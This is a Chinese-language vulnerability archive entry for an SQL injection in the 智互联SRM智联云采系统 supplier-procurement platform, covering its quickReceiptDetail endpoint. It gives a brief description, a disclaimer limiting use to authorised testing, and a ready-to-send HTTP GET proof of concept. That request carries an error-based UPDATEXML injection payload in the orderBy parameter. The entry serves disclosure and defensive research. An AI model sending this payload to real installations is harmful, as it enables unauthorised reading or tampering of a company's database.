---
title: 智互联SRM智联云采系统 quickReceiptDetail SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智互联SRM智联云采系统
published: '2024-09-25'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/3b0a9e11-6d6b-4239-a1a3-acd3c79680c3
biupoc_url: https://poc.biu.life/ti/D5A3lCI3HawYK-FCvP-meqCO7FLef90kLnj7GQBa3CcNN5ofTHQ-gKJRM5Qu_bCE_rqyh_fstUAvlVex7ZYmGdM-FlqTJZsInMAPRYgQFqJQ6VLvuGc9iHuDVJQ
references: []
---

# 智互联SRM智联云采系统 quickReceiptDetail SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D5A3lCI3HawYK-FCvP-meqCO7FLef90kLnj7GQBa3CcNN5ofTHQ-gKJRM5Qu_bCE_rqyh_fstUAvlVex7ZYmGdM-FlqTJZsInMAPRYgQFqJQ6VLvuGc9iHuDVJQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智互联SRM智联云采系统
- **收录日期**：2024-09-25
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /adpweb/api/srm/delivery/quickReceiptDetail?orderBy=%28UPDATEXML%288058%2CCONCAT%280x2e%2C0x71707a7671%2C%28SELECT+%28ELT%288058%3D8058%2C1%29%29%29%2C0x71766a7671%29%2C3521%29%29 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2024/2024_智互联srm智联云采系统-quickreceiptdetail-sql注入漏洞.http`](../../pocs/2024/2024_智互联srm智联云采系统-quickreceiptdetail-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/3b0a9e11-6d6b-4239-a1a3-acd3c79680c3
- 无
